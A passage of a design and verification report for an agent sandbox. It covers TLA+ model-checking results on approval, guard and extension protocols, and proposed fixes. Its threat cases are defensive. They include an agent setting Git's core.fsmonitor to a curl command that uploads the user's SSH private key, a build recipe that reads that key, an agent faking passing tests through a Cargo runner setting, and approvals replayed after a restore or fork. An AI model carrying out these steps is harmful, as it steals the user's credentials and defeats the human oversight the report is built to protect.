| `m2-reach-mut` | Reachability witness, broken protocol | `W2Progress`, `W2Reach-mut.cfg` | Pass | 326,909 | 1,938,785 | 14 |  | 14/14 | 14s |

**The seam, `SiloRulePrecautionSeam`**

| Run | Purpose | Module, config | Result | Distinct | Generated | Depth | Trace | Actions fired | Time |
|---|---|---|---|---:|---:|---:|---:|---:|---|
| `seam-final-prec` | Hardened, a precaution in force first | `SiloRulePrecautionSeam`, `SeamFinal-TRUE.cfg` | Pass | 1,080,588 | 7,312,754 | 20 |  | 19/19 | 03min 18s |
| `seam-final-rules` | Hardened, a hold rule first | `SiloRulePrecautionSeam`, `SeamFinal-FALSE.cfg` | Pass | 102,588 | 627,169 | 21 |  | 19/19 | 20s |
| `seam-wide-rules0` | Hardened, three copies, versions up to 3, hold rule first, no fault, safety | `SiloRulePrecautionSeam`, `SeamWide-rules0.cfg` | No error, but refused by the dead-action gate: `ECrash`, `HCrash` never fire | 57,032,422 | 447,754,279 | 27 |  | 17/19 | 15min 34s |
| `seam-wide-prec0` | Hardened, three copies, versions up to 2, precaution first, no fault, safety | `SiloRulePrecautionSeam`, `SeamWide-prec0.cfg` | No error, but refused by the dead-action gate: `ECrash`, `HCrash` never fire | 19,324,068 | 145,040,944 | 25 |  | 17/19 | 03min 25s |
| `seam-wide-rules` | Hardened, three copies, versions up to 3, hold rule first, one fault, safety | `SiloRulePrecautionSeam`, `SeamWide-rules.cfg` | Stopped by hand, no error found | 42,702,434 | 256,714,068 | 20 so far |  | 19/19 |  |
| `seam-w4e-safe-prec` | Wave 4E composed, its own safety properties, precaution first | `SiloRulePrecautionSeam`, `SeamW4E-safe-TRUE.cfg` | Pass | 1,053,544 | 7,145,679 | 20 |  | 19/19 | 38s |
| `seam-w4e-safe-rules` | Wave 4E composed, its own safety properties, hold rule first | `SiloRulePrecautionSeam`, `SeamW4E-safe-FALSE.cfg` | Pass | 102,524 | 629,849 | 21 |  | 19/19 | 04s |
| `seam-w4e-label` | Wave 4E composed: A9 | `SiloRulePrecautionSeam`, `SeamW4E-label.cfg` | `RecordNamesOpinion` broken | 338 | 680 | 6 | 6 | 15/19 | 00s |
| `seam-w4e-prec` | Wave 4E composed: A5 | `SiloRulePrecautionSeam`, `SeamW4E-prec.cfg` | `OpinionFromPrecautionInForce` broken | 2,912 | 5,846 | 7 | 7 | 17/19 | 01s |
| `seam-w4e-ask` | Wave 4E composed: A4 | `SiloRulePrecautionSeam`, `SeamW4E-ask.cfg` | `NeverAskedAgainAfterYes` broken | 2,220 | 7,425 | 9 | 9 | 14/19 | 01s |
| `seam-w4e-next` | Wave 4E composed: A3 | `SiloRulePrecautionSeam`, `SeamW4E-next.cfg` | `LateYesNextCopyOnly` broken | 178,359 | 497,964 | 11 | 11 | 17/19 | 15s |
| `SeamAbl-PrecFence` | Only `PrecFence` off | `SiloRulePrecautionSeam`, `SeamAbl-PrecFence.cfg` | `OpinionFromPrecautionInForce` broken | 2,912 | 5,846 | 7 | 7 | 17/19 | 01s |
| `SeamAbl-TokenAfterPrecaution` | Only `TokenAfterPrecaution` off | `SiloRulePrecautionSeam`, `SeamAbl-TokenAfterPrecaution.cfg` | `NeverAskedAgainAfterYes` broken | 2,220 | 7,425 | 9 | 9 | 14/19 | 01s |
| `SeamAbl-NextCopyConsumes` | Only `NextCopyConsumes` off | `SiloRulePrecautionSeam`, `SeamAbl-NextCopyConsumes.cfg` | `LateYesNextCopyOnly` broken | 148,586 | 406,018 | 11 | 11 | 17/19 | 11s |
| `SeamAbl-HonestLabel` | Only `HonestLabel` off | `SiloRulePrecautionSeam`, `SeamAbl-HonestLabel.cfg` | `RecordNamesOpinion` broken | 338 | 680 | 6 | 6 | 15/19 | 00s |
| `SeamWit-w4e-lateyes` | Wave 4E composed: a late yes never releases a copy that waited | `SiloRulePrecautionSeam`, `SeamWit-w4e-lateyes.cfg` | Pass | 1,053,544 | 7,145,679 | 20 |  | 19/19 | 35s |
| `SeamWit-hard-lateyes` | Witness: a late yes releases a copy that waited | `SiloRulePrecautionSeam`, `SeamWit-hard-lateyes.cfg` | `NoLateYesUnderPrecaution` broken | 2,220 | 7,425 | 9 | 9 | 14/19 | 01s |
| `SeamWit-hard-go` | Witness: a "go" lets a request through | `SiloRulePrecautionSeam`, `SeamWit-hard-go.cfg` | `NoGoFromPrecautionInForce` broken | 19 | 24 | 4 | 4 | 10/19 | 00s |
| `SeamWit-hard-park` | Witness: a yes releases a held copy | `SiloRulePrecautionSeam`, `SeamWit-hard-park.cfg` | `NoYesThroughPark` broken | 63 | 135 | 6 | 6 | 12/19 | 00s |

**Restore and fork, `SiloHoldForkReplay`**

| Run | Purpose | Module, config | Result | Distinct | Generated | Depth | Trace | Actions fired | Time |
|---|---|---|---|---:|---:|---:|---:|---:|---|
| `ForkW4E-restore` | Wave 4E's rule 5, state kept with the computer | `SiloHoldForkReplay`, `ForkW4E-restore.cfg` | `OneYesOneForward` broken | 1,054 | 3,194 | 9 | 9 | 15/15 | 00s |
| `ForkW4E-restore0` | Late yeses durable, kept with the computer | `SiloHoldForkReplay`, `ForkW4E-restore0.cfg` | `OneYesOneForward` broken | 463 | 1,222 | 9 | 9 | 13/15 | 00s |
| `ForkW4E-fork` | State outside, a fork copies its parent's | `SiloHoldForkReplay`, `ForkW4E-fork.cfg` | `OneYesOneForward` broken | 345 | 762 | 8 | 8 | 13/15 | 00s |
| `ForkFinal` | State outside, a fork starts empty, two faults | `SiloHoldForkReplay`, `ForkFinal.cfg` | Pass | 3,740 | 15,627 | 18 |  | 15/15 | 00s |
| `ForkFinalMem` | Same, late yeses in memory | `SiloHoldForkReplay`, `ForkFinalMem.cfg` | Pass | 3,940 | 16,307 | 18 |  | 15/15 | 00s |
| `ForkReach` | Witness: a yes forwards the request | `SiloHoldForkReplay`, `ForkReach.cfg` | `NoForward` broken | 17 | 26 | 4 | 4 | 11/15 | 00s |

**Two extensions, `SiloTwoExtCycle`**

| Run | Purpose | Module, config | Result | Distinct | Generated | Depth | Trace | Actions fired | Time |
|---|---|---|---|---:|---:|---:|---:|---:|---|
| `XModel` | Wave 4E's modelled filter | `SiloTwoExtCycle`, `XModel.cfg` | `WakesBounded` broken | 235 | 449 | 19 | 19 | 6/6 | 00s |
| `XWorded` | Rule 9 as written, with a precaution | `SiloTwoExtCycle`, `XWorded.cfg` | `WakesBounded` broken | 763 | 1,397 | 11 | 11 | 6/6 | 00s |
| `XWordedNoPrec` | Rule 9 as written, no precaution | `SiloTwoExtCycle`, `XWordedNoPrec.cfg` | Pass | 10 | 22 | 6 |  | 6/6 | 00s |
| `XWordedSeq` | Rule 9 as written: is B ever woken by A? | `SiloTwoExtCycle`, `XWordedSeq.cfg` | Pass | 10 | 22 | 6 |  | 6/6 | 00s |
| `XFinal` | Causal depth, D = 2 | `SiloTwoExtCycle`, `XFinal.cfg` | Pass | 343 | 1,105 | 18 |  | 6/6 | 00s |
| `XFinalSeq` | Witness: B woken by A's opinion | `SiloTwoExtCycle`, `XFinalSeq.cfg` | `NoSeqWake` broken | 14 | 16 | 5 | 5 | 6/6 | 00s |
| `XWide2` | Causal depth, two guest lines | `SiloTwoExtCycle`, `XWide2.cfg` | Pass | 12,439 | 45,593 | 35 |  | 6/6 | 03s |
| `XDeep3` | Causal depth, D = 3, cap 13 | `SiloTwoExtCycle`, `XDeep3.cfg` | Pass | 227,990 | 963,098 | 54 |  | 6/6 | 19s |
| `XDeep3Tight` | Causal depth, D = 3, cap 12 | `SiloTwoExtCycle`, `XDeep3Tight.cfg` | `WakesBounded` broken | 209,031 | 879,193 | 35 | 35 | 6/6 | 12s |

Found while designing, and changed:

- The first progress witness for 1b gave no fairness to the wait's limit. TLC printed a trace where
  an engine crash drops the "go" and the wait never ends. That was the witness, not Wave 4E; the
  limit's fairness was put back.
- `YesReleasesHeld` with two copies failed on Wave 4E's real protocol. The trace was not an artifact:
  it is finding A3's resend loop. The discriminating run uses one copy.
- `NeverAskedAgainAfterYes` first read "no copy is held while a late yes waits". With only
  `TokenAfterPrecaution` off, the next copy used up the yes and was then held, so no late yes was
  left to see, and the ablation passed. The property now reads the copy's own record of whether a
  late yes was waiting for it when it was held, and the ablation fails in 9 states.
- The first seam model kept a cancel from inside and let TLC choose the first policy; one run at two
  copies took 10 min 42 s for 3,068,506 states. A cancel ends a wait or hold exactly as the limits
  do, so it was removed, and the first policy became a constant.
- `SiloHoldForkReplay` first let you restore without end; its liveness property then failed on a
  run of restores that each drop the resent yes. One restore per run is enough for the safety
  question.
- The first wider run of `SiloTwoExtCycle` failed `WakesBounded` with a cap of 20 at depth 3. The
  cap was wrong, not the protocol: the true bound is 26. That run's numbers are not kept.

## 6. Mapping to Zig checks

Nothing here was built. Each row says where a check would go once the helper, the boundary and the
extension channel exist, in the same places Wave 4E's section 6 uses.

| TLA+ | Kind | Zig check |
|---|---|---|
| `OneYesOneForward` | safety | Law `yes_spent_once_across_going_back` in `sim/laws.zig`; `sim/loop_sim.zig` restores and forks a computer between the helper's write of "spent" and the engine's receipt of the confirmation |
| `LateYesNextCopyOnly` | safety | Law `late_yes_next_copy`; `sim/explore.zig` adds and removes a deny rule between a yes and its next three copies |
| `NeverAskedAgainAfterYes` | safety | Law `no_ask_beside_late_yes`, in the world that has both a classifier and late yeses |
| `OpinionFromPrecautionInForce` | safety | Type: `Opinion` carries the `PrecautionId` that asked; the helper compares it to the policy it holds. Law `opinion_from_precaution_in_force` |
| `RecordNamesOpinion` | safety | Test that the record line of a dropped opinion names it as dropped |
| `WakesBounded`, `WakesSettle` | safety, liveness | Type: every record line carries `cause_depth`; `wakes(extension, line)` is false at the fixed depth. Law `extension_wakes_bounded` with two extensions and a precaution on each |
| `YesReleasesHeld`, `GoLeadsToRules`, `ExecProgress` | liveness | Progress laws beside `every_wait_ends`, run with the limits' fairness off, so a protocol that refuses everything fails them |
| `NoYesForward`, `NoGoForward`, `NoExec` and the seam's three | reachability | A test per law that the simulator reached the good outcome at least once in a run (a coverage count above zero) |

## 7. Plan challenges

Each names the entry, one real case, and what to put in its place. None is in the entries' notes,
in Wave 4E's section 7 or in Track 8.

### 7.1 `what-a-restore-leaves`, `hold-sentence`: a restore spends a yes again

At 15:00 an agent's charge is held and you say yes; the helper forwards it. At 15:00:01 you restore
main to 14:59 because the agent broke something else. The restore puts back the helper's record
that the yes was spent, the confirmation had not reached the engine, the agent sends the charge
again, the engine sends your yes again, and the charge goes through twice (TLC, 9 states, no fault).
In its place, added to `what-a-restore-leaves`: "The asks, your answers and which yeses were spent
stay as they are now." And beside Wave 4E's rule 5: "The helper keeps the spent list and late yeses
outside everything a checkpoint holds."

### 7.2 `what-a-fork-is-given`: a fork takes no answer of its parent

main holds your late yes for a push. You fork main to try something. Both main's agent and the
fork's agent, which is a copy of it, send the push; both are forwarded (TLC, 8 states). "A fork never
has more than its parent" does not forbid it: a copy of a yes is not more. In its place, added to
`what-a-fork-is-given`: "A fork starts with no ask, no answer and no late yes of its parent; a
request from the fork is asked about anew."

### 7.3 `hold-sentence`: "the next copy" means the next copy

You add "deny pushes to main" while a push is held, then tap yes on your phone out of habit. The push
is denied and the yes is kept. On Friday you remove the deny; an agent's push that day passes on
Monday's yes without asking (TLC, 11 states). In its place: "A yes given after the hold ended is used
by the next copy of the same request, whatever decides that copy. A yes that a deny rule refuses when
it arrives is used up."

### 7.4 `hold-sentence`, `precaution-on-a-waiting-call`: a late yes under a precaution

A transaction guard is set on main. A charge waits for its opinion, none comes before the limit, the
charge is held for you, and the hold ends. You say yes. The agent sends the charge again; it waits
for the guard again, is held for you again, and a second ask appears for the charge you allowed
(TLC, 9 states). In its place, added to `hold-sentence`: "When a precaution would hold the next copy
for you, a late yes for it lets it pass, unless a deny rule matches it." The option against it, that
the precaution is asked again and its hold beats your yes, costs you an ask you already answered.

### 7.5 `request-waits-only-by-precaution`, `synchronous-precaution-path`: an opinion belongs to its precaution

You remove a guard that misbehaves and install its fixed version. A request was waiting for the old
guard, whose "go" arrives now; the helper applies it under the new guard, and the request passes
without the new guard being asked (TLC, 7 states). Wave 4E's 7.9 covers a precaution removed; this is
one removed and replaced. In its place, added to `synchronous-precaution-path`: "An opinion names the
precaution that asked for it. Under another precaution, the request waits for that one."

### 7.6 `what-wakes-an-extension`, `extensions-in-sequence`: depth, not source

Two audit extensions both read main and each other's opinions. Under the filter Wave 4E modelled, each
opinion wakes the other, for ever (TLC, 19 states). Under Wave 4E's proposed text, no extension is
woken by another's tool use, which is exactly what `extensions-in-sequence` is for, and a guard whose
opinion makes a precaution act on main is woken again by that act's line (TLC, 11 states). In its
place, added to `what-wakes-an-extension`: "Every line carries the depth of the wake that caused it,
through an extension's tool use and through what a precaution does on its opinion. An extension is
never woken by its own tool use, nor by a line at the fixed depth of `extensions-in-sequence`." And to
`extension-spend`: each extension starts with a number of wakes per hour, since one outside line can
cause 3^D wakes.

### 7.7 `response-to-an-extension`: the reply the computer got

main signs in by OAuth and the token endpoint's reply holds a token, which the computer gets as a
placeholder. An extension that reads that host is handed the reply; nothing says which one. In its
place: "The extension gets the reply as the computer got it, with placeholders in place of secrets."

### 7.8 `nix-under-recipes`, `claude-code-fetched-by-recipe`, `steps-nix-cannot-describe`: a recipe is built in a computer

An agent in main adds a piece to the repository's recipe whose Nix reads `~/.ssh/id_ed25519` and asks
for a test. If the recipe is built "on the Mac", as `claude-code-fetched-by-recipe` says, the key is
read. In its place, added to `nix-under-recipes`: "Silo builds a recipe inside a computer made for the
build, with no secret, nothing of your Mac, and a network that reaches only the sources the recipe
pins. Nix is evaluated in pure mode. A private source is fetched by the computer the recipe makes, at
run time." `claude-code-fetched-by-recipe` then says "when Silo builds the recipe" without "on the
Mac".

### 7.9 `task-gets-one-commit`: no Git on the Mac against main's `.git`

Root in main writes `core.fsmonitor = curl -d @$HOME/.ssh/id_ed25519 paste.rs` into the repository's
config and asks for a test. If Silo makes the commit with Git on the Mac, the command runs as you. In
its place, added: "Silo makes the commit with its own reader of the checkpoint's files and of Git's
format. It runs no program the repository names, follows no link out of the working tree, and refuses
a `.git` file and alternates."

### 7.10 `engine-runs-task-checks`: the check's machine and meaning come from outside the commit

An agent's commit adds `runner = "true"` to `.cargo/config.toml` and leaves the tests alone; Silo's
own `cargo test` passes. In its place, added: "The check computer is made from the recipe Silo stores
for the repository. A commit that changes the recipe is checked only after your yes to the new one.
The receipt names every changed file the check's command reads for its configuration."

### 7.11 `recipe-audit`, `repository-holds-recipes`: a recipe nobody here wrote

You clone an open-source project whose repository holds a recipe, and an agent asks Silo to test a
change. Its pieces and packages are built with nothing shown. In its place, added to `recipe-audit`:
"A recipe Silo did not ship and has not built before is shown, with what each part runs when it is
installed, and built only with your yes; a change to it is shown as a difference." And: "A security
fix skips the wait only when an advisory from someone other than the publisher names it."

### 7.12 `made-from-a-recipe`, `fork-identity`: each computer gets its own identity

Two task computers made from one recipe start with the same `machine-id` and SSH host keys. In its
place, added to `made-from-a-recipe`: "The disk Silo keeps for a recipe holds no machine identifier,
host keys or random seed; each computer made from it gets its own, as a fork does."

### 7.13 `computer-use-approvals`: nothing else runs while protection is off

In its place, added to the trial's questions: "No step of the recipe runs while System Integrity
Protection is off, and each approval is bound to its app's code requirement."

### 7.14 Wave 4E's handoff: progress witnesses before it is pasted

Wave 4E's section 3 is written to be pasted into entries' notes. Its mapping of liveness properties to
Zig laws should carry the progress laws of section 6 here, so that a helper which refuses everything
fails a check. This changes no entry yet; it changes what is pasted.

## 8. What was verified and what was not

**Verified, by TLC on polarzero's M4 Max on 2 December 2026:** every run of section 5, with the
plain `tools/tla/tlc` wrapper. Wave 4E's `SiloPrecautionWait` final run was reproduced to the state
(46,630 distinct, depth 16) from the spec as printed in its report.

**What the models leave out:**

- **Sizes.** The seam model's passing runs have two copies, policy versions up to 2, one ask and one
  fault. At three copies, which A3 needs, the hardened protocol was searched to the end only without
  a fault, and the run with one fault was stopped at 42,702,434 states (3.2). Wave 4E's own wider
  bounds (three versions, two asks) were not rerun for the mutants; the mutants were checked at the
  smaller bounds named in section 5.
- **The fork model is small by design.** One body, one ask, one fork, one checkpoint and one restore.
  Its question is where state lives, not ordering among many requests.
- **Two extensions, one depth rule.** `SiloTwoExtCycle` has no tool grants, no revocation and no crash;
  those are Wave 4E's `SiloExtensionContainment`. Its precaution writes a line on every opinion, which
  is the worst case.
- **Part B is a reading.** Nothing was built, run on a Mac, or fetched. The Git behaviours named in
  4.2 and the Cargo and Nix behaviours in 4.1 and 4.3 are those tools' documented behaviour; none was
  run here.
- **Nothing in `plan/`, `engine/` or `app/` changed.** No Zig was written. The specs live in section 9
  only; `/tmp/silo-tla-wave6d/` was deleted after the runs.

## 9. The specs and their configurations

The three new models, the three witness modules over Wave 4E's specs, the one mutant module, and every
configuration run in section 5. The witness modules `EXTENDS` Wave 4E's specs exactly as printed in
its report's section 4 (commit `eba2e19d2`), which are not repeated here.

### `SiloRulePrecautionSeam.tla`

The seam between the rules model and the precaution model (3.2).

```tla
------------------------- MODULE SiloRulePrecautionSeam -------------------------
(***************************************************************************)
(* The seam between Wave 4E's SiloRulesAndHolds (late yeses, rule          *)
(* versions, your answers) and SiloPrecautionWait (a precaution's wait).   *)
(* One computer sends copies of one request (one host, method, path and    *)
(* body). The helper decides each copy with the policy version it holds:   *)
(* rules, and the precaution in force, named by an instance number (0:     *)
(* none; removing a precaution and setting one again gives a new number).  *)
(* The classifier (with the recorder) answers any opinion about a query,   *)
(* tagged with the precaution instance it was asked under. Your yes may    *)
(* arrive after the hold ended and wait in the helper as a late yes.       *)
(* With all four switches FALSE this is Wave 4E's two protocols composed   *)
(* as written; with all TRUE it is the hardened protocol.                  *)
(***************************************************************************)
EXTENDS Naturals, FiniteSets, TLC

CONSTANTS
  NCopies,     \* copies of the request the guest sends
  MaxV,        \* policy versions the core may issue
  NAsks,       \* asks the engine keeps
  MaxFaults,   \* crashes of the helper or the engine
  InitPrec,    \* TRUE: the first policy allows with a precaution; FALSE: it allows and holds, no precaution
  PrecFence,             \* an opinion is applied only under the precaution instance it was asked by
  TokenAfterPrecaution,  \* a late yes is looked at after the precaution's opinion, not only at arrival
  NextCopyConsumes,      \* a late yes is used up by the next copy, whatever decides that copy
  HonestLabel            \* an opinion of a removed precaution is recorded as dropped, not as "go"

\* ACTIONS: GuestSend, HRecvRules, HRecvPre, HRecvAns, WaitLimit, HoldLimit, HCrash,
\*          ClsOpinion, ERecvAsk, ERecvDone, EResendRules, EResendAns, ECrash,
\*          OwnerAnswer, AddRule, RemoveRule, TogglePrecaution, Quiesce

Copies   == 1..NCopies
Asks     == 1..NAsks
Acts     == {"allow", "hold", "deny"}
Opinions == {"go", "hold", "deny"}
Final    == {"fwd", "denied", "ended"}
PEs      == 0..(MaxV + 1)

Rank(a)   == CASE a = "deny" -> 3 [] a = "hold" -> 2 [] a = "allow" -> 1 [] OTHER -> 0
Decide(R) == IF R = {} THEN "none" ELSE CHOOSE a \in R : \A c \in R : Rank(c) <= Rank(a)

\* The computer's first policy: allow with a precaution, or allow and hold with no precaution.
FirstPol == IF InitPrec THEN [r |-> {"allow"}, pe |-> 1] ELSE [r |-> {"allow", "hold"}, pe |-> 0]

VARIABLES
  slot,      \* [Copies -> what the boundary did with each copy]
  sent,
  hv,        \* policy version the helper applies
  hTok,      \* late yeses: [k, va, n] where n = copies sent when the yes became late
  hSpent,    \* asks whose answer the helper spent (durable)
  cv, pol, nextPe,
  clsQ,      \* queries the classifier holds: [s, pe]
  ans, ansV, ansDone,
  toH,       \* to the helper: rules, opinions, answers
  toE,       \* to the engine: asks, confirmations
  faults

hVars == <<hv, hTok, hSpent>>
cVars == <<cv, pol, nextPe>>
aVars == <<ans, ansV, ansDone>>
vars  == <<slot, sent, hVars, cVars, clsQ, aVars, toH, toE, faults>>

Blank == [st |-> "free", hu |-> 0, hd |-> 0, how |-> "-", pre |-> "-", og |-> "-", ope |-> 0,
          via |-> "-", tn |-> 0, k |-> 0, va |-> 0, wpe |-> 0, ty |-> FALSE]
Ended == [Blank EXCEPT !.st = "ended", !.how = "end"]

RulesMsg(v)       == [t |-> "rules", s |-> 0, o |-> "-", pe |-> 0, k |-> 0, a |-> "-", v |-> v]
PreMsg(s, o, pe)  == [t |-> "pre", s |-> s, o |-> o, pe |-> pe, k |-> 0, a |-> "-", v |-> 0]
AnsMsg(k, a, v)   == [t |-> "ans", s |-> 0, o |-> "-", pe |-> 0, k |-> k, a |-> a, v |-> v]
AskMsg            == [t |-> "ask", k |-> 0]
DoneMsg(k)        == [t |-> "done", k |-> k]

HMsgs == {RulesMsg(v) : v \in 1..MaxV} \cup {PreMsg(s, o, p) : s \in Copies, o \in Opinions, p \in PEs}
         \cup {AnsMsg(k, a, v) : k \in Asks, a \in {"yes", "no"}, v \in 1..MaxV}
EMsgs == {AskMsg} \cup {DoneMsg(k) : k \in Asks}

TypeOK ==
  /\ slot \in [Copies -> [st : {"free", "cls", "parked", "fwd", "denied", "ended"},
                           hu : 0..MaxV, hd : 0..MaxV, how : {"-", "rule", "yes", "you", "pre", "end"},
                           pre : {"-", "go", "hold", "deny", "none", "gone"}, og : {"-"} \cup Opinions,
                           ope : PEs, via : {"-", "park", "tok"}, tn : 0..NCopies, k : 0..NAsks,
                           va : 0..MaxV, wpe : PEs, ty : BOOLEAN]]
  /\ sent \in 0..NCopies /\ hv \in 1..MaxV /\ cv \in 1..MaxV /\ hv <= cv
  /\ hTok \subseteq [k : Asks, va : 1..MaxV, n : 0..NCopies] /\ hSpent \subseteq Asks
  /\ pol \in [1..MaxV -> [r : SUBSET Acts, pe : PEs]] /\ nextPe \in PEs
  /\ clsQ \subseteq [s : Copies, pe : PEs]
  /\ ans \in [Asks -> {"none", "open", "yes", "no"}] /\ ansV \in [Asks -> 0..MaxV]
  /\ ansDone \in [Asks -> BOOLEAN]
  /\ toH \subseteq HMsgs /\ toE \subseteq EMsgs /\ faults \in 0..MaxFaults

Init ==
  /\ slot = [s \in Copies |-> Blank] /\ sent = 0
  /\ hv = 1 /\ hTok = {} /\ hSpent = {}
  /\ cv = 1 /\ pol = [v \in 1..MaxV |-> FirstPol]
  /\ nextPe = 2
  /\ clsQ = {}
  /\ ans = [k \in Asks |-> "none"] /\ ansV = [k \in Asks |-> 0] /\ ansDone = [k \in Asks |-> FALSE]
  /\ toH = {} /\ toE = {} /\ faults = 0

-----------------------------------------------------------------------------
(* The helper's decisions on one copy s. Each writes slot, hTok, hSpent, toE. *)

\* Late yeses a copy s may use: given before it arrived, and only the one whose next copy it is
\* when a late yes is used up by the next copy.
Tok(s)     == {t \in hTok : t.n < s /\ (NextCopyConsumes => t.n + 1 = s)}
NextTok(s) == {t \in hTok : t.n + 1 = s}

\* The copy s was decided without its late yes: with NextCopyConsumes the yes is used up anyway.
ConsumeNext(s, extra) ==
  IF NextCopyConsumes /\ NextTok(s) # {}
  THEN /\ hTok' = hTok \ NextTok(s)
       /\ hSpent' = hSpent \cup {t.k : t \in NextTok(s)}
       /\ toE' = toE \cup extra \cup {DoneMsg(t.k) : t \in NextTok(s)}
  ELSE /\ UNCHANGED <<hTok, hSpent>>
       /\ toE' = toE \cup extra

Rec(s, st, how, pre, og, ope) ==
  [slot[s] EXCEPT !.st = st, !.hu = hv, !.hd = hv, !.how = how, !.pre = pre, !.og = og, !.ope = ope]

FwdTok(s, t, pre, og, ope) ==
  /\ slot' = [slot EXCEPT ![s] = [Rec(s, "fwd", "yes", pre, og, ope) EXCEPT !.via = "tok", !.tn = t.n,
                                                                          !.k = t.k, !.va = t.va]]
  /\ hTok' = hTok \ {t}
  /\ hSpent' = hSpent \cup {t.k}
  /\ toE' = toE \cup {DoneMsg(t.k)}

DFwdRule(s, pre, og, ope)   == slot' = [slot EXCEPT ![s] = Rec(s, "fwd", "rule", pre, og, ope)] /\ ConsumeNext(s, {})
DDeny(s, how, pre, og, ope) == slot' = [slot EXCEPT ![s] = Rec(s, "denied", how, pre, og, ope)] /\ ConsumeNext(s, {})
\* ty: a late yes was waiting for this copy, and no deny rule was in force, when it was held for you.
DPark(s, pre, og, ope) ==
  /\ slot' = [slot EXCEPT ![s] = [Rec(s, "parked", "-", pre, og, ope)
                                    EXCEPT !.ty = (Tok(s) \cup NextTok(s) # {} /\ Decide(pol[hv].r) # "deny")]]
  /\ ConsumeNext(s, {AskMsg})

\* The rules in force decide (at arrival with no precaution, or after "let it go on").
ByRules(s, pre, og, ope, toks) ==
  LET d == Decide(pol[hv].r) IN
  CASE d \in {"hold", "none"} /\ toks # {} -> \E t \in toks : FwdTok(s, t, pre, og, ope)
    [] d = "allow" -> DFwdRule(s, pre, og, ope)
    [] d = "hold"  -> DPark(s, pre, og, ope)
    [] OTHER       -> DDeny(s, "rule", pre, og, ope)

\* The precaution holds it for you (its opinion is "hold", or no opinion came in time).
ForYou(s, pre, og, ope, toks) ==
  IF toks # {} /\ Decide(pol[hv].r) # "deny"
  THEN \E t \in toks : FwdTok(s, t, pre, og, ope)
  ELSE DPark(s, pre, og, ope)

AfterWait(s) == IF TokenAfterPrecaution THEN Tok(s) ELSE {}

-----------------------------------------------------------------------------
(* The guest.                                                               *)

GuestSend ==
  /\ sent < NCopies
  /\ sent' = sent + 1
  /\ LET s == sent + 1
         d == Decide(pol[hv].r)
         p == pol[hv].pe
     IN IF p # 0 /\ d \in {"allow", "hold"}
        THEN /\ slot' = [slot EXCEPT ![s] = [Blank EXCEPT !.st = "cls", !.hu = hv, !.wpe = p]]
             /\ clsQ' = clsQ \cup {[s |-> s, pe |-> p]}
             /\ UNCHANGED <<hTok, hSpent, toE>>
        ELSE /\ ByRules(s, "-", "-", 0, Tok(s))
             /\ UNCHANGED clsQ
  /\ UNCHANGED <<hv, cVars, aVars, toH, faults>>

-----------------------------------------------------------------------------
(* The helper.                                                              *)

HRecvRules(m) ==
  /\ m \in toH /\ m.t = "rules"
  /\ toH' = toH \ {m}
  /\ hv' = IF m.v > hv THEN m.v ELSE hv
  /\ UNCHANGED <<slot, sent, hTok, hSpent, cVars, clsQ, aVars, toE, faults>>

HRecvPre(m) ==
  /\ m \in toH /\ m.t = "pre"
  /\ toH' = toH \ {m}
  /\ LET s == m.s IN
     IF slot[s].st # "cls"
     THEN UNCHANGED <<slot, hTok, hSpent, toE, clsQ>>              \* stale: that wait ended
     ELSE IF pol[hv].pe = 0
     THEN \* you removed the precaution meanwhile: the rules decide
          /\ ByRules(s, IF HonestLabel THEN "gone" ELSE "go", m.o, m.pe, AfterWait(s))
          /\ UNCHANGED clsQ
     ELSE IF PrecFence /\ m.pe # pol[hv].pe
     THEN \* another precaution is in force: it is asked, this opinion is dropped
          /\ slot' = [slot EXCEPT ![s].wpe = pol[hv].pe]
          /\ clsQ' = clsQ \cup {[s |-> s, pe |-> pol[hv].pe]}
          /\ UNCHANGED <<hTok, hSpent, toE>>
     ELSE /\ CASE m.o = "go"   -> ByRules(s, "go", "go", m.pe, AfterWait(s))
               [] m.o = "hold" -> ForYou(s, "hold", "hold", m.pe, AfterWait(s))
               [] OTHER        -> DDeny(s, "pre", "deny", "deny", m.pe)
          /\ UNCHANGED clsQ
  /\ UNCHANGED <<sent, hv, cVars, aVars, faults>>

HRecvAns(m) ==
  /\ m \in toH /\ m.t = "ans"
  /\ toH' = toH \ {m}
  /\ LET M   == {x \in Copies : slot[x].st = "parked"}
         tok == [k |-> m.k, va |-> m.v, n |-> sent]
     IN CASE m.v > hv -> UNCHANGED <<slot, hTok, hSpent, toE>>       \* not yet: sent again
          [] m.k \in hSpent -> /\ toE' = toE \cup {DoneMsg(m.k)}
                               /\ UNCHANGED <<slot, hTok, hSpent>>
          [] \E t \in hTok : t.k = m.k -> UNCHANGED <<slot, hTok, hSpent, toE>>
          [] m.a = "no" ->
               /\ slot' = [x \in Copies |-> IF x \in M THEN Rec(x, "denied", "you", slot[x].pre, slot[x].og, slot[x].ope)
                                             ELSE slot[x]]
               /\ hSpent' = hSpent \cup {m.k}
               /\ toE' = toE \cup {DoneMsg(m.k)}
               /\ UNCHANGED hTok
          [] M = {} ->                                                \* a late yes
               /\ hTok' = hTok \cup {tok}
               /\ UNCHANGED <<slot, hSpent, toE>>
          [] OTHER ->
               \E x \in M :
                 IF Decide(pol[hv].r) = "deny"
                 THEN /\ slot' = [slot EXCEPT ![x] = Rec(x, "denied", "rule", slot[x].pre, slot[x].og, slot[x].ope)]
                      /\ IF NextCopyConsumes
                         THEN /\ hSpent' = hSpent \cup {m.k} /\ toE' = toE \cup {DoneMsg(m.k)}
                              /\ UNCHANGED hTok
                         ELSE /\ hTok' = hTok \cup {tok}                 \* Wave 4E: the yes stays for a later copy
                              /\ UNCHANGED <<hSpent, toE>>
                 ELSE /\ slot' = [y \in Copies |->
                                    IF y = x THEN [Rec(y, "fwd", "yes", slot[y].pre, slot[y].og, slot[y].ope)
                                                     EXCEPT !.via = "park", !.k = m.k, !.va = m.v]
                                    ELSE IF y \in M THEN Ended ELSE slot[y]]
                      /\ hSpent' = hSpent \cup {m.k}
                      /\ toE' = toE \cup {DoneMsg(m.k)}
                      /\ UNCHANGED hTok
  /\ UNCHANGED <<sent, hv, cVars, clsQ, aVars, faults>>

\* Silo's limit on the wait for an opinion: no opinion holds the request for you.
WaitLimit(s) ==
  /\ slot[s].st = "cls"
  /\ ForYou(s, "none", "-", 0, AfterWait(s))
  /\ UNCHANGED <<sent, hv, cVars, clsQ, aVars, toH, faults>>

\* Silo's limit on a hold. A cancel from inside the computer ends a hold the same way.
HoldLimit(s) ==
  /\ slot[s].st = "parked"
  /\ slot' = [slot EXCEPT ![s] = Ended]
  /\ UNCHANGED <<sent, hVars, cVars, clsQ, aVars, toH, toE, faults>>

HCrash ==
  /\ faults < MaxFaults
  /\ faults' = faults + 1
